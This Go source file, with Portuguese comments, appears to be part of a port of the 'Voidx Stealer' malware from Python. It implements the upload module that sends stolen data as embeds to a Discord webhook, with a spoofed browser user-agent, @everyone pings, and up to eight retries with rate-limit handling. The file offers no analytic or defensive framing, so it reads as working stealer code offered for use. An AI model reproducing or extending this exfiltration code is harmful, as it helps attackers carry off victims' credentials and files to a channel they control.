package upload

import (
	"bytes"
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net/http"
	"strconv"
	"strings"
	"time"
)

// Constantes replicadas do voidx.py (upload()/upl05dT4k31).
const (
	// footerText é o texto fixo do footer de todo embed (o voidx.py usa
	// "Voidx Stealer" no footer em todos os casos).
	footerText   = "Voidx Stealer"
	defaultColor = 2895667
	userAgent    = "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:102.0) Gecko/20100101 Firefox/102.0"
)

type Embed struct {
	Title, Description, Color string
	// Author é o objeto "author": usado pelo embed "kiwi" do voidx.py
	// (author.name = "Voidx | File Stealer"), que não tem title nem fields.
	Author string
	Fields []Field
}

type Field struct {
	Name   string `json:"name"`
	Value  string `json:"value"`
	Inline bool   `json:"inline"`
}

type embedJSON struct {
	Title       string  `json:"title,omitempty"`
	Description string  `json:"description,omitempty"`
	Color       int     `json:"color"`
	Fields      []Field `json:"fields,omitempty"`
	Author      *author `json:"author,omitempty"`
	Footer      footer  `json:"footer"`
}

type author struct {
	Name string `json:"name"`
}

type footer struct {
	Text string `json:"text"`
}

// SendWebhook replica L04durl1b do voidx.py: POST JSON {content, embeds,
// attachments}, até 8 tentativas. Sem "username"/"avatar_url": o payload não
// sobrescreve a identidade configurada no webhook do Discord.
func SendWebhook(ctx context.Context, hook, content string, embeds []Embed) error {
	payload := map[string]any{
		"content":          content,
		"attachments":      []string{},
		"allowed_mentions": map[string]any{"parse": []string{"everyone"}},
	}
	var out []embedJSON
	for _, e := range embeds {
		color := defaultColor
		if n, err := strconv.Atoi(e.Color); err == nil {
			color = n
		}
		var auth *author
		if e.Author != "" {
			auth = &author{Name: e.Author}
		}
		out = append(out, embedJSON{
			Title:       e.Title,
			Description: e.Description,
			Color:       color,
			Fields:      e.Fields,
			Author:      auth,
			Footer:      footer{Text: footerText},
		})
	}
	payload["embeds"] = out

	body, err := json.Marshal(payload)
	if err != nil {
		return err
	}

	var lastErr error
	for range 8 {
		if err := ctx.Err(); err != nil {
			return err
		}
		req, err := http.NewRequestWithContext(ctx, http.MethodPost, hook, bytes.NewReader(body))
		if err != nil {
			return err
		}
		req.Header.Set("Content-Type", "application/json")
		req.Header.Set("User-Agent", userAgent)

		resp, err := http.DefaultClient.Do(req)
		if err != nil {
			lastErr = err
			continue
		}
		if resp.StatusCode == http.StatusTooManyRequests {
			// 429: lê Retry-After/body, drena, dorme e retenta.
			wait := parseRetryAfter(resp)
			_, _ = io.Copy(io.Discard, resp.Body)
			resp.Body.Close()
			if wait > 0 {
				select {
				case <-ctx.Done():
					return ctx.Err()
				case <-time.After(wait):
				}
			}
			lastErr = errors.New("webhook: 429 rate limited")
			continue
		}
		if resp.StatusCode >= 400 && resp.StatusCode < 500 {
			// outro 4xx: payload inválido, webhook deletado, etc. Não retenta.
			_, _ = io.Copy(io.Discard, resp.Body)
			resp.Body.Close()
			return fmt.Errorf("webhook: status %d (no retry)", resp.StatusCode)
		}
		_, _ = io.Copy(io.Discard, resp.Body)
		resp.Body.Close()
		if resp.StatusCode/100 == 2 {
			return nil
		}
		lastErr = fmt.Errorf("webhook: status %d", resp.StatusCode)
	}
	return lastErr
}

// parseRetryAfter extrai o tempo de espera de um 429: header Retry-After
// (segundos, int ou float) ou, na ausência, o body JSON {"retry_after": X.X}.
// Default 5s; cap de 30s (não dorme mais que isso mesmo se o Discord pedir).
func parseRetryAfter(resp *http.Response) time.Duration {
	const (
		fallback = 5 * time.Second
		maxWait  = 30 * time.Second
	)

	var d time.Duration
	if h := resp.Header.Get("Retry-After"); h != "" {
		if f, err := strconv.ParseFloat(strings.TrimSpace(h), 64); err == nil {
			d = time.Duration(f * float64(time.Second))
		}
	} else {
		body, _ := io.ReadAll(io.LimitReader(resp.Body, 1024))
		var p struct {
			RetryAfter float64 `json:"retry_after"`
		}
		if err := json.Unmarshal(bytes.TrimSpace(body), &p); err == nil && p.RetryAfter > 0 {
			d = time.Duration(p.RetryAfter * float64(time.Second))
		}
	}
	if d <= 0 {
		d = fallback
	}
	if d > maxWait {
		d = maxWait
	}
	return d
}
